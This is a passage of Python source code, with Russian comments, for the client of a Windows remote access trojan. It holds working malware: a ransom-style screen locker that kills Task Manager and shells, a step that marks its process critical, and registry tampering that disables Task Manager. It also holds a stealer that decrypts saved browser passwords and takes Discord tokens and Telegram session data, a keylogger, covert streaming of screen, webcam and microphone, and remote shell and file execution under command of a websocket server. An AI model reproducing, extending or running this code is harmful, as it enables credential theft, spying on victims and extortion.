            if pygame and pygame.mixer.get_init(): pygame.mixer.music.stop(); pygame.mixer.quit()
        except: pass
        try: _locker_window.destroy()
        except: pass
        globals()["_locker_window"] = None

    def _taskkiller():
        while not unlocked.is_set():
            try:
                if psutil:
                    for p in psutil.process_iter(["name"]):
                        if (p.info.get("name") or "").lower() in ("taskmgr.exe","cmd.exe","powershell.exe","regedit.exe","processhacker.exe"):
                            try: p.kill()
                            except: pass
            except: pass
            time.sleep(1.0)

    threading.Thread(target=_taskkiller, daemon=True).start()

    def _alarm():
        base = os.path.dirname(os.path.abspath(sys.argv[0]))
        ap = os.path.join(base, "alarm.mp3")
        if os.path.exists(ap) and pygame:
            try:
                pygame.mixer.init(); pygame.mixer.music.load(ap); pygame.mixer.music.set_volume(1.0); pygame.mixer.music.play(-1)
                unlocked.wait(); return
            except: pass
        if winsound:
            while not unlocked.is_set():
                try:
                    winsound.Beep(800, 180)
                    if unlocked.is_set(): break
                    winsound.Beep(1200, 180)
                except: pass
                time.sleep(0.1)

    threading.Thread(target=_alarm, daemon=True).start()
    _locker_window.mainloop()

def unlock_locker():
    global _locker_window
    if _locker_window and _locker_window.winfo_exists():
        try: _locker_window.destroy()
        except: pass
        _locker_window = None

# --- ЗАЩИТА ---
def make_critical():
    if sys.platform != "win32": return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except: pass

def disable_taskmgr():
    if not winreg: return
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер отключён."})
    except: pass

def enable_taskmgr():
    if not winreg: return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер разблокирован."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
    except: pass
    os._exit(0)

# --- СТИЛЕР ---
def _read_browser_master_key(local_state_path):
    if not local_state_path or not os.path.exists(local_state_path): return None
    if win32crypt is None: return None
    try:
        with open(local_state_path, "r", encoding="utf-8", errors="ignore") as f:
            state = json.load(f)
        enc_key_b64 = state.get("os_crypt", {}).get("encrypted_key")
        if not enc_key_b64: return None
        enc_key = base64.b64decode(enc_key_b64)
        if enc_key[:5] == b"DPAPI": enc_key = enc_key[5:]
        return win32crypt.CryptUnprotectData(enc_key, None, None, None, 0)[1]
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[STEALER] key error: {e}"})
        return None

def _decrypt_v10(ciphertext, master_key):
    if ciphertext is None or master_key is None: return None
    try:
        if len(ciphertext) < 3 + 12 + 16: return None
        if ciphertext[:3] not in (b"v10", b"v11"): return None
        nonce = ciphertext[3:15]
        tag = ciphertext[-16:]
        data = ciphertext[15:-16]
        try:
            from Crypto.Cipher import AES
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(data, tag)
        except ImportError:
            try:
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                return AESGCM(master_key).decrypt(nonce, data + tag, None)
            except: return None
    except: return None

def _copy_sqlite(src, dst):
    if sqlite3 is None: return False
    try:
        s = sqlite3.connect(src, timeout=3)
        d = sqlite3.connect(dst)
        s.backup(d)
        d.close(); s.close()
        return True
    except:
        try:
            shutil.copy2(src, dst)
            for ext in ("-wal", "-shm"):
                if os.path.exists(src + ext): shutil.copy2(src + ext, dst + ext)
            return True
        except: return False

def _collect_browser(name, user_data_dir):
    out = []
    login_db = os.path.join(user_data_dir, "Default", "Login Data")
    local_state = os.path.join(user_data_dir, "Local State")
    if not os.path.exists(login_db): return out
    master_key = _read_browser_master_key(local_state)
    tmp = os.path.join(tempfile.gettempdir(), f"l_{name}_{os.getpid()}.db")
    try:
        if not _copy_sqlite(login_db, tmp): return out
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        rows = cur.fetchall()
        for url, user, enc in rows:
            if not user and not enc: continue
            plain = None
            if isinstance(enc, bytes) and enc[:3] in (b"v10", b"v11"):
                try:
                    dec = _decrypt_v10(enc, master_key)
                    if dec: plain = dec.decode("utf-8", errors="ignore")
                except: pass
            elif isinstance(enc, bytes) and win32crypt:
                try: plain = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                except: plain = None
            if plain: out.append(f"[{name}] {url} | {user} | {plain}")
        conn.close()
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[STEALER] {name} error: {e}"})
    finally:
        try: os.remove(tmp)
        except: pass
    return out

def steal_all():
    try:
        send_ws_json({"type": "log", "text": "=== SYSTEM ==="})
        os_name = platform.system()
        os_rel = platform.release()
        username = getpass.getuser()
        hostname = socket.gethostname()
        
        lines = [f"OS: {os_name} {os_rel}", f"User: {username}", f"Host: {hostname}"]
        
        if psutil:
            try:
                lines.append(f"CPU: {platform.processor()}")
                lines.append(f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB")
            except: pass
            
        send_ws_json({"type": "log", "text": "\n".join(lines)})

        send_ws_json({"type": "log", "text": "\n=== BROWSER PASSWORDS ==="})
        browsers = {
            "Chrome":  os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
            "Edge":    os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
            "Opera":   os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
            "Brave":   os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
            "Yandex":  os.path.expandvars(r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
            "Vivaldi": os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\User Data"),
        }
        for name, path in browsers.items():
            if not path or not os.path.isdir(path): continue
            send_ws_json({"type": "log", "text": f"[STEALER] checking {name}..."})
            try:
                res = _collect_browser(name, path)
                if res:
                    for r in res: send_ws_json({"type": "log", "text": r})
            except Exception as e:
                send_ws_json({"type": "log", "text": f"[STEALER] {name} failed: {e}"})

        send_ws_json({"type": "log", "text": "\n=== DISCORD TOKENS ==="})
        discord_dirs = [
            os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
            os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
            os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
        ]
        token_re = re.compile(r"(?:mfa\.[\w-]{84}|[\w-]{24,28}\.[\w-]{6,7}\.[\w-]{27,38})")
        for d in discord_dirs:
            if not os.path.isdir(d): continue
            for fn in os.listdir(d):
                if not (fn.endswith(".ldb") or fn.endswith(".log")): continue
                try:
                    with open(os.path.join(d, fn), "r", errors="ignore") as f: data = f.read()
                    for m in token_re.finditer(data): send_ws_json({"type": "log", "text": f"Token: {m.group(0)}"})
                except: pass

        send_ws_json({"type": "log", "text": "\n=== TELEGRAM TDATA ==="})
        tg = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
        if os.path.isdir(tg):
            try:
                zip_path = os.path.join(tempfile.gettempdir(), f"tg_{os.getpid()}.zip")
                shutil.make_archive(zip_path[:-4], "zip", tg)
                with open(zip_path, "rb") as f: b64 = base64.b64encode(f.read()).decode()
                send_ws_json({"type": "file", "name": "tdata.zip", "b64": b64})
                send_ws_json({"type": "log", "text": f"tdata archived: {os.path.getsize(zip_path)} bytes"})
            except Exception as e:
                send_ws_json({"type": "log", "text": f"tdata error: {e}"})
                
        send_ws_json({"type": "log", "text": "\n=== STEALER FINISHED ==="})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"CRITICAL STEALER ERROR: {e}"})

# --- КЕЙЛОГГЕР ---
def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None:
        send_ws_json({"type": "log", "text": "[KL] pip install keyboard"})
        return
    if _kl_running: return
    _kl_running = True

    def _on_key(event):
        if not _kl_running: return
        try:
            _kl_buffer.append(event.name)
            if event.name in ("space", "enter", "tab"): _kl_buffer.append(" ")
        except: pass

    try:
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False
        send_ws_json({"type": "log", "text": f"[KL] ошибка: {e}"})

def stop_keylogger():
    global _kl_running, _kl_hook
    if not _kl_running: return
    _kl_running = False
    if _kl_hook and keyboard:
        try: keyboard.unhook(_kl_hook)
        except:
            try: keyboard.unhook_all()
            except: pass
    _kl_hook = None
    _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен, буфер очищен."})

def kl_flush_worker():
    global _kl_buffer
    while True:
        time.sleep(1.0)
        if not _kl_running: continue
        if _kl_buffer:
            try:
                text = "".join(_kl_buffer)
                _kl_buffer.clear()
                send_ws_json({"type": "log", "text": f"[KL] {text}"})
            except: pass

threading.Thread(target=kl_flush_worker, daemon=True).start()

# --- СИСТЕМА ---
def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text": f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions() if p.fstype)
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try: procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except: pass
            send_ws_json({"type": "proc_list", "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil:
            psutil.Process(int(pid)).kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] убит {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] ошибка: {e}"})

def run_file_b64(filename, b64data):
    try:
        path = os.path.join(tempfile.gettempdir(), filename)
        with open(path, "wb") as f: f.write(base64.b64decode(b64data))
        os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] запущен: {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] ошибка: {e}"})

# --- СТРИМИНГ ---
def stream_screen(fps=30, quality=80, maxw=1280):
    if not cv2 or not np: return
    try: import mss
    except ImportError: return
    
    _stream_stop_event.clear()
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            interval = 1.0 / max(1, fps)
            
            while not _stream_stop_event.is_set():
                t0 = time.time()
                img = np.array(sct.grab(mon))
                if img.shape[1] > maxw:
                    r = maxw / img.shape[1]
                    img = cv2.resize(img, (maxw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), quality])
                
                if ok:
                    send_ws_bin_direct(b"SCREEN:" + buf.tobytes())
                
                dt = time.time() - t0
                if interval - dt > 0: time.sleep(interval - dt)
    except Exception as e:
        pass

def stream_webcam():
    if not cv2: return
    
    _cam_stop_event.clear()
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened():
        cap = cv2.VideoCapture(0)
        
    if not cap.isOpened(): return

    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
    cap.set(cv2.CAP_PROP_FPS, 15)
    
    try:
        while not _cam_stop_event.is_set():
            ret, frame = cap.read()
            if not ret:
                time.sleep(0.05)
                continue
            
            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 70])
            if ok:
                send_ws_bin_direct(b"WEBCAM:" + buf.tobytes())
            time.sleep(0.05)
    except: pass
    finally:
        cap.release()

def stream_mic():
    if sd is None: return
    
    _mic_stop_event.clear()
    
    def callback(indata, frames, time_info, status):
        if _mic_stop_event.is_set(): return
        try:
            if not _mic_queue.full():
                _mic_queue.put_nowait(indata.tobytes())
        except: pass

    def _mic_sender():
        while not _mic_stop_event.is_set():
            try:
                chunk = _mic_queue.get(timeout=0.5)
                send_ws_bin_direct(b"MIC:" + chunk)
            except queue.Empty:
                continue
            except Exception:
                pass

    threading.Thread(target=_mic_sender, daemon=True).start()

    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype="int16", 
                            callback=callback, blocksize=512, latency='low'):
            while not _mic_stop_event.is_set():
                time.sleep(0.1)
    except Exception:
        try:
            with sd.InputStream(channels=1, samplerate=48000, dtype="int16", 
                                callback=callback, blocksize=512, latency='low'):
                while not _mic_stop_event.is_set():
                    time.sleep(0.1)
        except Exception as e:
            pass

# --- КОМАНДЫ ---
def _run_cmd_shell(cmd):
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        full = f'chcp 65001>nul & {cmd}'
        r = subprocess.check_output(full, shell=True, stderr=subprocess.STDOUT, timeout=15, creationflags=flags)
        send_ws_json({"type": "log", "text": r.decode("utf-8", errors="replace")})
    except Exception: pass

def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        p = args.split()
        fps = int(p[0]) if len(p) > 0 and p[0].isdigit() else 30
        qual = int(p[1]) if len(p) > 1 and p[1].isdigit() else 80
        maxw = int(p[2]) if len(p) > 2 and p[2].isdigit() else 1280
        
        _stream_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_screen, args=(fps, qual, maxw), daemon=True).start()
        
    elif name == "stop_stream":
        _stream_stop_event.set()
        
    elif name == "start_mic":
        _mic_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_mic, daemon=True).start()
        
    elif name == "stop_mic":
        _mic_stop_event.set()
        
    elif name == "webcam_on":
        _cam_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_webcam, daemon=True).start()
        
    elif name == "webcam_off":
        _cam_stop_event.set()

    elif name == "effect_shake": effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert": effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor": effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod": effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer": run_screamer()

    elif name == "open_url":
        url = args.strip()
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)

    elif name == "lock_pc":
        seg = args.split("|||", 2)
        pwd = seg[0].strip() if len(seg) > 0 else "123"
        txt = seg[1] if len(seg) > 1 else "Заблокировано"
        tg = seg[2] if len(seg) > 2 else "@contact"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
    elif name == "unlock_pc":
        unlock_locker()

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "enable_taskmgr": enable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)

    elif name == "steal_start": threading.Thread(target=steal_all, daemon=True).start()
    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    elif name == "kl_clear":
        _kl_buffer.clear()
        send_ws_json({"type": "log", "text": "[KL] буфер очищен."})

    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)

    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()

    else:
        threading.Thread(target=_run_cmd_shell, args=(cmd,), daemon=True).start()

# --- СОЕДИНЕНИЕ ---
async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    while True:
        try:
            async with websockets.connect(url, max_size=200 * 1024 * 1024, ssl=ssl_ctx, ping_interval=20, ping_timeout=20) as ws:
                ws_conn = ws
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: threading.Thread(target=handle_command, args=(d["cmd"],), daemon=True).start()
                        except: pass
        except: pass
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
